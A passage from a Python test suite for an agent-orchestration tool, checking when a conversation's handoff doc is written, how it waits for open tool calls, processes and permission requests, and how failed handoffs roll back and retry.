        self.assertEqual(self.reply_of(first), "ECHO: take your time")      # it ran to its end
        self.assertTrue(until(lambda: len(calls) == 2, 10), mine.notes)
        self.assertEqual(calls[1]["open"], 0)

    def test_a_conversation_that_is_not_due_takes_waiting_cards_as_before(self):
        self.use(1000)
        mine, lane, _ = self.started("not-due", wait=2, FAKE_ACP_TAKES="2")
        self.goes_ahead()
        calls = self.hook(mine)
        first = self.say(lane, "Long", "take your time")
        self.assertTrue(until(lambda: self.entry(lane)["working"] == [first], 10))
        second = self.say(lane, "Meanwhile", "words that came meanwhile")
        self.assertEqual(self.reply_of(first), "ECHO: take your time")
        self.assertEqual(self.reply_of(second), "ECHO: words that came meanwhile")
        self.assertEqual(calls, [])
        self.assertIsNone(self.entry(lane).get("handoff"))
        self.assertEqual(self.logged("new_session"), ["fake-session-1"])

    def test_a_due_lane_whose_handoff_can_go_ahead_answers_its_cards_while_a_background_command_runs(self):
        # a background command (a build, a worker in a terminal) runs on after its turn: the moment waits for it,
        # however long it runs, and the lane's cards are handed over and answered meanwhile
        mine, lane, folder, handoffs = self.writes("call-cards", FAKE_ACP_BACKGROUND="1")
        calls = self.hook(mine)
        self.use(150000)
        build = self.say(lane, "Build", "open a call")      # its report makes it due, and its call runs on
        self.assertTrue(self.reply_of(build))
        self.assertTrue(until(lambda: self.stage(lane) == "due", 10))
        self.assertTrue(until(lambda: self.entry(lane)["working"] == [], 10))
        self.assertEqual(mine._running[lane].client.open_calls(), 1)
        for words in ("words while the call runs", "more words while it runs"):
            card = self.say(lane, "Meanwhile", words)
            self.assertEqual(self.reply_of(card, 20), "ECHO: " + words)
        self.assertEqual(calls, [])
        card = self.say(lane, "End", "end the call")
        self.assertEqual(self.reply_of(card), "ECHO: end the call")
        self.assertTrue(until(lambda: len(calls) == 1, 10), mine.notes)
        self.assertEqual(calls[0]["open"], 0)

    # -- running
    def nothing_comes(self, calls, count, seconds=1.5):
        time.sleep(seconds)
        self.assertEqual(len(calls), count)

    def no_handoff(self):
        """For this test, no handoff goes ahead (HANDOFF_GOES_AHEAD off): the
        due mark alone is looked at, with no doc tried at a due turn's end."""
        patch = mock.patch.object(lanes, "HANDOFF_GOES_AHEAD", False)
        patch.start()
        self.addCleanup(patch.stop)

    def goes_ahead(self):
        """For this test, a handoff can go ahead (HANDOFF_GOES_AHEAD), and a due
        conversation's listen calls wait a second."""
        for patch in (mock.patch.object(lanes, "HANDOFF_GOES_AHEAD", True),
                      mock.patch.object(lanes, "HANDOFF_LISTEN", 1)):
            patch.start()
            self.addCleanup(patch.stop)

    def due_and_idle(self, name, entry=None, **env):
        """A running agent whose handoff is due and whose first safe moment has
        come and gone, the recorded step in place, a handoff able to go ahead."""
        self.goes_ahead()
        self.use(1000)
        mine, lane, folder = self.started(name, entry, wait=2, **env)
        calls = self.hook(mine)
        self.use(150000)
        card = self.say(lane, "Due", "words that make it due")
        self.assertEqual(self.reply_of(card), "ECHO: words that make it due")
        self.assertTrue(until(lambda: len(calls) == 1, 10), mine.notes)
        return mine, lane, calls

    def test_no_safe_moment_while_a_turn_is_open(self):
        mine, lane, calls = self.due_and_idle("moment-turn", FAKE_ACP_STALL="1")
        self.say(lane, "Stuck", "stall here")
        self.assertTrue(until(lambda: self.board.holds_claim(lane), 10))
        self.nothing_comes(calls, 1)

    def test_no_safe_moment_while_a_turn_is_held_for_a_worker(self):
        mine, lane, calls = self.due_and_idle("moment-worker", FAKE_ACP_HOLD="1", FAKE_ACP_BOARD=self.board.base,
                                              FAKE_ACP_KEY_FILE=str(self.board.key_file))
        held = self.say(lane, "Long job", "please start a worker for me")
        self.assertEqual(self.reply_of(held), "Dispatched. The worker is running.")
        self.assertTrue(until(lambda: not self.board.holds_claim(lane), 10))
        self.assertEqual(mine._running[lane].client.turns_open(), 1)
        self.nothing_comes(calls, 1)
        # the next card ends the held turn; once the worker's result is in, the moment comes
        card = self.say(lane, "Short one", "a plain question")
        self.assertEqual(self.reply_of(card), "ECHO: a plain question")
        self.assertTrue(until(lambda: len(calls) == 2, 10), mine.notes)
        self.assertEqual(calls[1]["open"], 0)

    def test_no_safe_moment_while_a_background_commands_tool_call_is_open(self):
        mine, lane, calls = self.due_and_idle("moment-call", FAKE_ACP_BACKGROUND="1")
        card = self.say(lane, "Build", "open a call")
        self.assertTrue(self.reply_of(card))
        self.assertTrue(until(lambda: self.entry(lane)["working"] == [], 10))
        self.assertEqual(mine._running[lane].client.open_calls(), 1)
        self.nothing_comes(calls, 1)
        card = self.say(lane, "End", "end the call")
        self.assertEqual(self.reply_of(card), "ECHO: end the call")
        self.assertTrue(until(lambda: len(calls) == 2, 10), mine.notes)

    def test_no_safe_moment_while_a_process_a_command_started_runs(self):
        mine, lane, calls = self.due_and_idle("moment-process", {"group_check": True}, FAKE_ACP_BACKGROUND="1")
        card = self.say(lane, "Spawn", "spawn a process")
        self.assertTrue(self.reply_of(card))
        self.assertTrue(until(lambda: self.entry(lane)["working"] == [], 10))
        pid = self.logged("spawned")[0]
        self.addCleanup(self.end_process, pid)
        self.assertEqual(mine._running[lane].client.new_processes(), 1)
        self.nothing_comes(calls, 1)
        os.kill(pid, 9)
        self.assertTrue(until(lambda: len(calls) == 2, 15), mine.notes)

    def look_each_time(self):
        """For this test, what blocks a due handoff is looked at on each listen
        call (HANDOFF_BLOCK_GAP), so the line comes as soon as a turn ends."""
        patch = mock.patch.object(lanes, "HANDOFF_BLOCK_GAP", 0)
        patch.start()
        self.addCleanup(patch.stop)

    def test_a_due_handoff_held_back_by_a_tool_call_says_which_in_the_log_once(self):
        self.look_each_time()
        mine, lane, calls = self.due_and_idle("moment-log-call", FAKE_ACP_BACKGROUND="1")
        card = self.say(lane, "Build", "open a call")
        self.assertTrue(self.reply_of(card))
        # the turn's end: a line said while the turn was still open names it, and is not this one, nor
        # is one said while the turn's hand-over was still being finished (_open_hands, _kept), which
        # a listen call may look in on as the reply lands: what blocks then changes once more
        held = lambda: [n for n in list(mine.notes)
                        if "found no safe moment" in n and "open_calls" in n
                        and not any(word in n for word in ("turns_open", "_open_hands", "_kept"))]
        self.assertTrue(until(held, 15), mine.notes)
        said = len([n for n in list(mine.notes) if "found no safe moment" in n])
        time.sleep(2.5)         # more listen calls look, with nothing changed
        self.assertEqual(len([n for n in list(mine.notes) if "found no safe moment" in n]), said,
                         [n for n in list(mine.notes) if "found no safe moment" in n])
        [line] = held()
        self.assertEqual([n for n in mine.notes if "found no safe moment" in n][-1], line)
        self.assertIn("lane %s (due)" % lane, line)
        self.assertTrue(line.endswith("blocked by: open_calls = 1: [id tbg, tool execute, \"Run a build\", "
                                      "not a worker's, started %s]" % line[-9:-1]), line)
        self.assertNotIn("words of", line)      # no message text
        card = self.say(lane, "End", "end the call")
        self.assertEqual(self.reply_of(card), "ECHO: end the call")
        self.assertTrue(until(lambda: len(calls) == 2, 10), mine.notes)
        # once the moment came nothing more is said
        said = len([n for n in list(mine.notes) if "found no safe moment" in n])
        time.sleep(2.5)
        self.assertEqual(len([n for n in list(mine.notes) if "found no safe moment" in n]), said)

    def test_a_due_handoff_held_back_by_a_process_says_which_in_the_log(self):
        self.look_each_time()
        mine, lane, calls = self.due_and_idle("moment-log-process", {"group_check": True}, FAKE_ACP_BACKGROUND="1")
        card = self.say(lane, "Spawn", "spawn a process")
        self.assertTrue(self.reply_of(card))
        pid = self.logged("spawned")[0]
        self.addCleanup(self.end_process, pid)
        # the turn's end: a line said while the turn was still open names it, and is not this one, nor is
        # one said while the turn's hand-over was still being finished (_open_hands, _kept)
        held = lambda: [n for n in list(mine.notes) if "found no safe moment" in n
                        and not any(word in n for word in ("turns_open", "_open_hands", "_kept"))]
        self.assertTrue(until(held, 15), mine.notes)
        [line] = held()
        self.assertIn("new_processes = 1: [pid %d, started " % pid, line)
        self.assertIn('"sleep 300", parent %d' % mine._running[lane].client._proc.pid, line)
        os.kill(pid, 9)
        self.assertTrue(until(lambda: len(calls) == 2, 15), mine.notes)

    def test_no_safe_moment_while_a_request_for_the_persons_ok_waits(self):
        mine, lane, calls = self.due_and_idle("moment-asking", FAKE_ACP_PERMISSION="both")
        self.say(lane, "Ask", "run something")
        self.assertTrue(until(lambda: (self.entry(lane) or {}).get("asking"), 15))
        self.nothing_comes(calls, 1)

    @staticmethod
    def end_process(pid):
        try:
            os.kill(pid, 9)
        except OSError:
            pass

    # -- alone
    def test_with_no_handoff_step_a_due_lane_at_its_safe_moment_takes_and_answers_its_next_card(self):
        self.assertTrue(lanes.HANDOFF_GOES_AHEAD)       # as shipped; turned off here, so nothing writes a doc
        patch = mock.patch.object(lanes, "HANDOFF_GOES_AHEAD", False)
        patch.start()
        self.addCleanup(patch.stop)
        self.use(150000)
        # short listen calls, so the top of the listen loop, where the safe moment is taken, comes often
        mine, lane, _ = self.started("alone", wait=1, FAKE_ACP_HANDOFF="write")
        mine.handoff_instructions = str(self.skill)
        one = mine._running[lane]
        cuts = []
        cut = one.api.cut
        one.api.cut = lambda route: (cuts.append(route), cut(route))
        self.assertTrue(until(lambda: self.said(mine, "reached a safe moment for the due handoff of lane %s" % lane),
                              15), mine.notes)
        for words in ("words after the safe moment", "and more words"):
            card = self.say(lane, "Next", words)
            self.assertEqual(self.reply_of(card), "ECHO: " + words)
            self.assertTrue(until(lambda: self.entry(lane)["working"] == [], 10))
            time.sleep(2.5)     # past more listen calls, each with the safe moment at its top
        self.assertEqual(cuts, [])
        self.assertTrue(until(lambda: not one._off_now, 5))
        self.assertEqual(self.stage(lane), "due")
        self.assertEqual(self.said(mine, "reached a safe moment for the due handoff of lane %s" % lane), 1)
        self.assertEqual(self.logged("new_session"), ["fake-session-1"])
        self.assertEqual(mine.running(), [lane])
        self.assertEqual(self.handoff_prompts(), [])
        self.assertEqual(sorted(p.name for p in self.handoffs_of(lane).iterdir()), ["handover.md"])
        self.assertEqual(self.said(mine, "handoff doc"), 0)

    # -- written
    def test_at_the_safe_moment_the_handoff_skill_writes_the_doc_into_the_file_the_turn_names(self):
        internal, before_internal = self.internal(self.allowed / "written")
        mine, lane, folder, handoffs = self.writes("written", "blocked")
        self.assertEqual(handoffs, (self.folder / "handoffs" / lane).resolve())
        name = mine._running[lane].name
        self.assertEqual(name, "haiku-default-irm-06-1")
        before = self.posts()
        with mock.patch.object(lanes, "now", lambda: LATER):
            card = self.due_now(lane)
            self.assertTrue(until(lambda: self.stage(lane) == "fresh due", 20), mine.notes)
        at = time.localtime(LATER)
        doc = handoffs / ("handoff-%s-%s-%s-auto-%s.md" % (time.strftime("%Y%m%d", at), lane, name,
                                                           time.strftime("%H%M", at)))
        # the doc was kept (written), and the conversation then ended for it (fresh due, the next tests)
        self.assertEqual(self.entry(lane)["handoff"], {"stage": "fresh due", "since": LATER, "doc": str(doc),
                                                       "tries": 1})
        # the doc is the skill's, kept as it wrote it and made for this account alone; the record holds its
        # path and none of its text
        self.assertEqual(doc.read_text(), DOC)
        self.assertEqual(stat.S_IMODE(doc.stat().st_mode), 0o600)
        self.assertEqual(sorted(handoffs.iterdir()), sorted([doc, handoffs / "handover.md"]))
        self.assertNotIn("release notes wait", (self.folder / "agents.json").read_text())
        # the doc is listed in the folder's handover.md, once, which is dated the day it was listed
        self.assertEqual(self.moc(lane), ["- [[%s]]" % doc.stem])
        self.assertIn("updated: %s\n" % time.strftime("%Y%m%d", at), (handoffs / "handover.md").read_text())
        self.assertEqual(stat.S_IMODE((handoffs / "handover.md").stat().st_mode), 0o600)
        # nothing in the project's internal folder is touched, and nothing is written there
        self.assertEqual(self.snapshot(internal), before_internal)
        # one turn of the operator's own, after the card's: the skill named, and exactly that file, with the
        # person's frontmatter linking the folder's list of docs
        asked = self.handoff_prompts()
        self.assertEqual(asked, [lanes.cards.handoff_text(75, agent_names.HANDOFF_DEFAULT, str(self.skill), str(doc),
                                                          time.strftime("%Y%m%d", at), name=name,
                                                          lessons=(str(handoffs / lanes.LESSONS), None, 0))])
        # the writer is told its code name, and to name itself as the doc's author and others by theirs
        self.assertIn("Your code name is haiku-default-irm-06-1. Name yourself by it as the author in the doc's description, "
                      "and name earlier conversations and workers by their code names", asked[0])
        self.assertIn('links:\n  - "[[handover]]"\ncreated: %s\n' % time.strftime("%Y%m%d", at), asked[0])
        self.assertEqual(self.prompts_seen()[-1], asked[0])
        self.assertTrue(self.prompts_seen()[-2].startswith("Card %s:" % card))
        # nothing of it is posted on any card, the blocked step included
        self.assertEqual(self.posts(), {**before, card: 1})
        self.assertEqual(self.said(mine, "asked the agent of lane %s to write its handoff doc by Facilitator's handoff "
                                         "instructions (try 1)" % lane), 1)
        self.assertEqual(self.said(mine, "the agent of lane %s wrote its handoff doc (%s, %d bytes; no lessons file yet)"
                                   % (lane, doc.name, len(DOC.encode()))), 1)
        self.assertEqual(self.said(mine, "auto mode blocked 1 step(s) in the handoff turn of lane %s" % lane), 1)
        self.assertEqual(len(self.handoff_prompts()), 1)
        self.assertEqual(self.logged("new_session"), ["fake-session-1"])

    # -- back
    def rolls_back(self, name, how, why):
        mine, lane, folder, handoffs = self.writes(name, how)
        before = self.posts()
        card = self.due_now(lane)
        self.assertTrue(until(lambda: self.said(mine, "the handoff of lane %s did not go ahead (%s); the conversation "
                                                      "goes on" % (lane, why)), 20), mine.notes)
        marks = self.entry(lane)["handoff"]
        self.assertEqual((marks["stage"], marks["doc"], marks["tries"]), ("due", None, 1))
        self.assertEqual(len(list(handoffs.iterdir())), 2)        # the file the turn left stays, by handover.md
        self.assertEqual(self.moc(lane), [])
        self.assertEqual(self.posts(), {**before, card: 1})
        card = self.say(lane, "Next", "words after the handoff")
        self.assertEqual(self.reply_of(card), "ECHO: words after the handoff")
        self.assertEqual(self.logged("new_session"), ["fake-session-1"])
        self.assertEqual(mine.running(), [lane])

    def test_an_empty_doc_rolls_the_handoff_back(self):
        self.rolls_back("back-empty", "empty", "its file is empty")

    def test_a_handoff_turn_cut_short_rolls_back(self):
        self.rolls_back("back-cut", "cut", "its turn ended with max_tokens, not end_turn")

    # -- tries
    def test_a_handoff_that_keeps_failing_is_tried_again_at_each_later_safe_moment_with_no_limit(self):
        mine, lane, folder, handoffs = self.writes("keeps-trying", "none")
        self.due_now(lane)
        for count in range(1, 6):
            self.assertTrue(until(lambda: self.tries(lane) == count and self.stage(lane) == "due", 20), mine.notes)
            # nothing of the agent has run since the try, so no turn comes of itself
            time.sleep(2.5)
            self.assertEqual(len(self.handoff_prompts()), count)
            card = self.say(lane, "More", "words %d" % count)
            self.assertEqual(self.reply_of(card), "ECHO: words %d" % count)
        # five turns wrote no doc: still due, never left, and the sixth comes at the next safe moment
        self.assertTrue(until(lambda: self.tries(lane) == 6 and self.stage(lane) == "due", 20), mine.notes)
        self.assertEqual(self.said(mine, "did not go ahead (no file was written at the path its turn named); the "
                                         "conversation goes on, and the handoff is tried again at its next safe "
                                         "moment (try 5 done)"), 1)
        self.assertEqual(self.said(mine, "it is left"), 0)
        self.assertEqual(len(self.handoff_prompts()), 6)
        # a compaction clears it, and it is due anew once the conversation fills again
        self.use(1000)
        card = self.say(lane, "Small", "words after a compaction")
        self.assertEqual(self.reply_of(card), "ECHO: words after a compaction")
        self.assertTrue(until(lambda: self.entry(lane)["handoff"] is None, 10))
        self.due_now(lane, "words that fill it again")
        self.assertTrue(until(lambda: self.said(mine, "a handoff is due for lane %s" % lane) == 2, 10))
        self.assertTrue(until(lambda: len(self.handoff_prompts()) == 7, 20))

    # -- asked
    def asked_on(self, card, seconds=30):
        """The request on the card, once it is there as the Stopped box: (the id of the step that waits, its
        command), the card's last reply being a reply of that step alone."""
        def waiting():
            found = self.board.card(card).get("replySteps") or {}
            return next(((s["id"], s["command"]) for s in found.get("steps", [])
                         if s["state"] == "waiting" and not s.get("answer")), None)
        self.assertTrue(until(waiting, seconds), "no request on the card: %r" % self.board.card(card).get("replySteps"))
        return waiting()

    def omni_of(self, mine, lane):
        """The lane's newest free Omni ticket, as the operator finds it for a request no card's turn asks."""
        card = lanes.cards.free_omni(mine._running[lane].api, lane)
        self.assertIsNotNone(card)
        return card

    def test_a_request_for_an_ok_in_the_handoff_turn_is_asked_on_the_newest_free_omni_ticket_and_the_turn_waits(self):
        mine, lane, folder, handoffs = self.writes("asked", "ask")
        clock = mock.patch.object(lanes, "now", lambda: LATER)
        clock.start()
        self.addCleanup(clock.stop)
        omni = self.omni_of(mine, lane)
        before = self.posts()
        card = self.due_now(lane)
        self.assertEqual(self.asked_on(omni), ("th", "Write the handoff doc"))
        self.assertEqual(self.board.card(omni)["reply"], "1 step blocked, work stopped")
        self.assertEqual(self.entry(lane)["asking"], {"card": omni, "options": 2})
        # the turn waits for the person: no doc, nothing rolled back, and the lane takes no card meanwhile
        time.sleep(2)
        self.assertEqual((self.stage(lane), self.tries(lane)), ("writing", 1))
        self.assertFalse(self.doc_of(handoffs, lane).exists())
        self.assertEqual(self.logged("permission"), [])
        self.assertEqual(self.posts(), {**before, card: 1, omni: 1})
        # the person's "Allow it" is read off the board's state and passed on: the turn goes on and the doc is kept
        self.board.press(omni, "allow", "th")
        self.assertTrue(until(lambda: self.said(mine, "passed the person's answer to a request for an OK to the agent "
                                                      "(option 1 of 2, lane %s)" % lane), 30), mine.notes)
        self.assertTrue(until(lambda: self.said(mine, "the agent of lane %s wrote its handoff doc" % lane), 30),
                        mine.notes)
        self.assertEqual(self.logged("permission"), [{"outcome": "selected", "optionId": "allow"}])
        self.assertEqual(self.doc_of(handoffs, lane).read_text(), DOC)
        # the answer still waits on the ticket for its claim, so the old conversation takes the ticket and answers
        # it once, with the line saying which option was passed on; then it ends for the doc
        passed = lanes.cards.ANSWERED_NOTE % ("Write the handoff doc", 1, "Allow")
        self.assertTrue(until(lambda: self.board.card(omni).get("reply") == "ECHO: " + passed, 40),
                        self.board.card(omni).get("reply"))
        self.assertTrue(until(lambda: self.stage(lane) == "fresh due", 30), (self.entry(lane), mine.notes))
        self.assertEqual(len(self.handoff_prompts()), 1)
        self.assertEqual(self.posts(), {**before, card: 1, omni: 2})
        self.assertTrue(until(lambda: mine.running() == [], 15), mine.notes)
        self.use(20000)
        second = self.next_card(mine, lane, folder, "words after the handoff")
        self.assertEqual(self.reply_of(second), "ECHO: words after the handoff")
        self.assertTrue(self.prompts_seen()[-1].startswith(self.first_prompt(lane, folder, second, text=DOC)))
        self.assertEqual(self.posts()[omni], 2)

    def test_a_request_for_an_ok_in_the_handoff_turn_goes_on_a_new_omni_ticket_when_none_is_free(self):
        mine, lane, folder, handoffs = self.writes("asked-new", "ask")
        first = self.omni_of(mine, lane)
        status, said = self.board.call("POST", "/done?box=%s&v=1" % first, "", page=True)
        self.assertEqual(status, 200, said)
        self.assertIsNone(lanes.cards.free_omni(mine._running[lane].api, lane))
        self.due_now(lane)
        self.assertTrue(until(lambda: lanes.cards.free_omni(mine._running[lane].api, lane), 30), mine.notes)
        made = lanes.cards.free_omni(mine._running[lane].api, lane)
        self.assertNotEqual(made, first)
        self.assertEqual(self.board.card(made)["title"], "Omni Ticket #2")
        self.asked_on(made)
        self.assertNotIn("replySteps", self.board.card(first))
        time.sleep(1.5)
        self.assertEqual((self.stage(lane), self.tries(lane)), ("writing", 1))

    def test_words_in_answer_to_a_request_in_the_handoff_turn_stop_it_and_reach_the_conversation_as_the_card(self):
        mine, lane, folder, handoffs = self.writes("asked-words", "ask")
        omni = self.omni_of(mine, lane)
        before = self.posts()
        card = self.due_now(lane)
        self.asked_on(omni)
        self.board.say(omni, "no, leave the note for later")
        self.assertTrue(until(lambda: self.said(mine, "the handoff of lane %s did not go ahead (the person answered "
                                                      "its request for an OK with words, which stop the turn)" % lane),
                              30), mine.notes)
        self.assertEqual((self.stage(lane), self.tries(lane)), ("due", 1))
        self.assertEqual(self.logged("permission"), ["withdrawn"])
        self.assertEqual(sorted(p.name for p in handoffs.iterdir()), ["handover.md"])
        # the person's words come to the conversation as the card, answered once
        self.assertTrue(until(lambda: self.board.card(omni).get("reply") == "ECHO: no, leave the note for later", 40),
                        self.board.card(omni).get("reply"))
        self.assertEqual(self.prompts_seen()[-1], "Card %s: Omni Ticket #1\n\nMessage from the person:\n"
                                                  "no, leave the note for later" % omni)
        self.assertEqual(self.posts(), {**before, card: 1, omni: 2})
        self.assertEqual((self.entry(lane)["state"], mine.running()), ("running", [lane]))
        self.assertIsNone(self.entry(lane).get("asking"))

    def test_the_agents_table_can_have_words_end_the_handoff_turn_by_an_option(self):
        mine, lane, folder, handoffs = self.writes("asked-option", "ask")
        mine.table["fake"]["words"] = lanes.agents.WORDS_OPTION + "reject"      # as Codex's entry has it
        omni = self.omni_of(mine, lane)
        self.due_now(lane)
        self.asked_on(omni)
        self.board.say(omni, "no, leave the note for later")
        self.assertTrue(until(lambda: self.said(mine, "the person answered its request for an OK with words, which "
                                                      "stop the turn"), 30), mine.notes)
        self.assertEqual((self.stage(lane), self.tries(lane)), ("due", 1))
        self.assertEqual(self.logged("permission"), [{"outcome": "selected", "optionId": "reject"}])
        self.assertTrue(until(lambda: self.board.card(omni).get("reply") == "ECHO: no, leave the note for later", 40))

    def test_a_request_for_an_ok_nobody_answers_ends_with_the_handoff_turns_time_limit(self):
        patch = mock.patch.object(lanes, "HANDOFF_TURN_SECONDS", 8)
        patch.start()
        self.addCleanup(patch.stop)
        mine, lane, folder, handoffs = self.writes("asked-late", "ask")
        omni = self.omni_of(mine, lane)
        self.due_now(lane)
        self.asked_on(omni)
        self.assertTrue(until(lambda: self.said(mine, "the handoff of lane %s did not go ahead (its turn did not end "
                                                      "within 8 seconds, so it was stopped)" % lane), 30), mine.notes)
        self.assertEqual((self.stage(lane), self.tries(lane)), ("due", 1))
        self.assertTrue(until(lambda: self.said(mine, "a request for an OK ended before an answer came"), 10), mine.notes)
        # the ticket still shows the request: the person's later answer goes over with the line saying it ended
        self.board.press(omni, "allow", "th")
        self.assertTrue(until(lambda: self.board.card(omni).get("reply") == "ECHO: " + lanes.cards.ENDED_NOTE, 40),
                        self.board.card(omni).get("reply"))
        self.assertEqual(self.prompts_seen()[-1].splitlines()[-1], lanes.cards.ENDED_NOTE)
        self.assertTrue(until(lambda: self.entry(lane).get("asking") is None, 10))

    # -- none
    def test_a_project_with_no_internal_folder_gets_its_handoff_in_its_own_handoffs_folder(self):
        mine, lane, folder, handoffs = self.writes("no-internal")
        self.assertFalse((folder.parent / (folder.name + "-internal")).exists())
        self.assertFalse((folder / (folder.name + "-internal")).exists())
        self.ended_for_doc(lane)
        doc = self.doc_of(handoffs, lane)
        self.assertEqual(self.entry(lane)["handoff"]["doc"], str(doc))
        self.assertEqual(doc.read_text(), DOC)
        self.assertEqual(self.moc(lane), ["- [[%s]]" % doc.stem])
        self.assertEqual(self.said(mine, "did not start"), 0)
        self.assertFalse((folder.parent / (folder.name + "-internal")).exists())

    def test_the_agent_is_given_its_own_handoffs_and_attachments_folders_and_no_other_at_each_start(self):
        mine, lane, folder = self.started("given")
        other, beside = self.lane("given-other")
        with mock.patch.object(lanes, "now", lambda: FIXED):
            mine.start(other, "fake", "", "haiku", str(beside), "given-other")
        handoffs = self.handoffs_of(lane)
        self.assertEqual(self.logged("directories"),
                         [{"how": "new", "folders": [str(handoffs), str(self.attachments_of(lane))]},
                          {"how": "new", "folders": [str(self.handoffs_of(other)), str(self.attachments_of(other))]}])
        # each level for this account alone, and the folder's list of docs made with it
        for level in (self.folder / "handoffs", handoffs, self.handoffs_of(other),
                      self.folder / "attachments", self.attachments_of(lane), self.attachments_of(other)):
            self.assertEqual(stat.S_IMODE(os.lstat(level).st_mode), 0o700, level)
        moc = handoffs / "handover.md"
        self.assertEqual(stat.S_IMODE(os.lstat(moc).st_mode), 0o600)
        day = time.strftime("%Y%m%d", time.localtime(FIXED))
        self.assertEqual(moc.read_text(), (
            "---\ntags:\nlinks:\ncreated: %s\nupdated: %s\nstatus: perpetual\nimportance: medium\n"
            "description: \"The list of the handoff docs written for the project given, one link per doc, oldest "
            "first. Facilitator's operator adds each doc once it is written.\"\n---\n\n# Handoffs of given\n\n")
            % (day, day))
        # picked up again after a restart, it is given the same folder, and handover.md is left as it is
        moc.write_text(moc.read_text() + "- [[a-doc-of-the-person]]\n")
        kept = moc.read_text()
        mine.close_all()
        again = self.generation()
        for thread in again.reload():
            thread.join(60)
        card = self.next_card(again, lane, folder, "words after the restart")
        self.assertEqual(self.reply_of(card), "ECHO: words after the restart")
        self.assertEqual(self.picked_up(), [("resume", "fake-session-1")])
        self.assertEqual(self.logged("directories")[2:],
                         [{"how": "resume", "folders": [str(handoffs), str(self.attachments_of(lane))]}])
        self.assertEqual(moc.read_text(), kept)

    def test_an_agent_that_offers_no_added_folders_is_given_none_and_starts_no_handoff(self):
        mine, lane, folder, handoffs = self.writes("no-folders", FAKE_ACP_DIRECTORIES="none")
        self.assertEqual((self.logged("new_session"), self.logged("directories")), (["fake-session-1"], []))
        self.assertFalse(handoffs.exists())
        self.due_now(lane)
        why = "its agent offers no added folders for a session, so it was not given the project's handoffs folder"
        self.assertTrue(until(lambda: self.said(mine, "a handoff of lane %s did not start: %s; its conversation goes on"
                                                % (lane, why)), 15), mine.notes)
        card = self.say(lane, "Next", "words after the moment")
        # nothing on the screen said so before: the next reply ends with one plain line saying why, once
        self.assertEqual(self.reply_of(card), "ECHO: words after the moment\n\n" + lanes.cards.no_handoff_line(why))
        again = self.say(lane, "After", "words after the line")
        self.assertEqual(self.reply_of(again), "ECHO: words after the line")
        self.assertEqual(self.handoff_prompts(), [])
        self.assertEqual((self.stage(lane), self.tries(lane)), ("due", 0))
        self.assertFalse(handoffs.exists())

    # -- failed
    def picks_up_after(self, name, how, state_why):
        mine, lane, folder, handoffs = self.writes(name, how)
        self.due_now(lane)
        self.assertTrue(until(lambda: self.entry(lane)["state"] == "failed", 30), mine.notes)
        self.assertIn(state_why, self.entry(lane)["reason"])
        # the rollback is written on the listen thread once the failure is recorded
        self.assertTrue(until(lambda: (self.stage(lane), self.tries(lane)) == ("due", 1), 10), self.entry(lane))
        # the conversation is kept: the next card picks it up again
        card = self.next_card(mine, lane, folder, "words after the failure")
        self.assertEqual(self.reply_of(card), "ECHO: words after the failure")
        self.assertEqual(self.picked_up(), [("resume", "fake-session-1")])
        self.assertEqual(self.logged("new_session"), ["fake-session-1"])
        self.assertEqual(self.entry(lane)["session"], "fake-session-1")

    def test_a_program_that_ends_in_the_handoff_turn_fails_and_the_next_card_picks_the_conversation_up(self):
        self.picks_up_after("crashed", "crash", "")

    def test_a_handoff_turn_that_does_not_end_once_stopped_fails_and_the_next_card_picks_the_conversation_up(self):
        for patch in (mock.patch.object(lanes, "HANDOFF_TURN_SECONDS", 1),
                      mock.patch.object(lanes, "HANDOFF_STOP_SECONDS", 1)):
            patch.start()
            self.addCleanup(patch.stop)
        self.picks_up_after("stalled", "stall", "the handoff turn did not end once it was stopped")

    # -- ended
    def test_a_kept_doc_ends_the_conversation_and_the_next_card_starts_the_new_one_from_it(self):
        mine, lane, folder, handoffs = self.writes("ended")
        before = self.entry(lane)
        pgid = mine._running[lane].client.pgid
        posts = self.posts()
        card = self.ended_for_doc(lane)
        doc = self.doc_of(handoffs, lane)
        self.assertEqual(doc.read_text(), DOC)
        # the old conversation is closed and its program's whole group ended, at the same safe moment
        self.assertTrue(until(lambda: mine.running() == [], 10), mine.notes)
        self.assertTrue(until(lambda: self.gone(pgid), 10))
        self.assertEqual(self.logged("closed"), ["fake-session-1"])
        ended = self.entry(lane)
        self.assertEqual((ended["state"], ended["session"], ended["name"]), ("off", "fake-session-1", before["name"]))
        self.assertEqual(ended["handoff"], {"stage": "fresh due", "since": LATER, "doc": str(doc), "tries": 1})
        self.assertEqual((ended["fresh"]["doc"], ended["fresh"]["session"]), (str(doc), None))
        self.assertNotIn("release notes wait", (self.folder / "agents.json").read_text())
        self.assertEqual(self.posts(), {**posts, card: 1})        # nothing of the handoff is posted
        self.assertEqual(len(self.handoff_prompts()), 1)
        # the next card starts the new conversation from the doc, which starts small
        self.use(20000)
        second = self.next_card(mine, lane, folder, "words after the handoff")
        self.assertEqual(self.reply_of(second), "ECHO: words after the handoff")
        self.assertEqual(self.logged("new_session"), ["fake-session-1", "fake-session-2"])
        self.assertEqual(self.picked_up(), [])
        first = self.prompts_seen()[-1]
        self.assertTrue(first.startswith(self.first_prompt(lane, folder, second, text=DOC)), first)
        self.assertTrue(first.endswith("words after the handoff"))
        self.assertTrue(until(lambda: self.entry(lane)["session"] == "fake-session-2", 10))
        moved = self.entry(lane)
        self.assertEqual((moved["past_sessions"], moved["fresh"], moved["handoff"]), (["fake-session-1"], None, None))
        self.assertEqual(moved["name"], "opus-default-irm-06-1")
        self.assertEqual((moved["state"], moved["introduced"]), ("running", True))
        self.assertEqual(self.posts(), {**posts, card: 1, second: 1})
        self.assertTrue(any("the record moved to it" in n for n in mine.notes), mine.notes)
        # the new conversation goes on, with its own handoff starting from nothing
        third = self.say(lane, "Third", "words of the third card")
        self.assertEqual(self.reply_of(third), "ECHO: words of the third card")
        self.assertTrue(self.prompts_seen()[-1].startswith("Card %s:" % third))
        self.assertIsNone(self.entry(lane)["handoff"])
        self.assertEqual(len(self.handoff_prompts()), 1)

    # -- the wake: the new conversation starts at once, with no card, when workers left notes
    def keep_doc(self, mine, lane, handoffs, notes=True, held=False, name="worker-demo-1", exists=True):
        """The conversation's doc is kept (written), with a note of a stopped worker (called name) when notes is
        true: its next safe moment ends it for the doc. The note's card, path. exists False: the doc is not
        there, as one lost since it was kept."""
        handoffs.mkdir(parents=True, exist_ok=True)
        doc = self.doc_of(handoffs, lane)
        if exists:
            doc.write_text(DOC)
            doc.chmod(0o600)
        card = self.say(lane, "Worker's card", "words of the worker's card")
        self.assertEqual(self.reply_of(card), "ECHO: words of the worker's card")
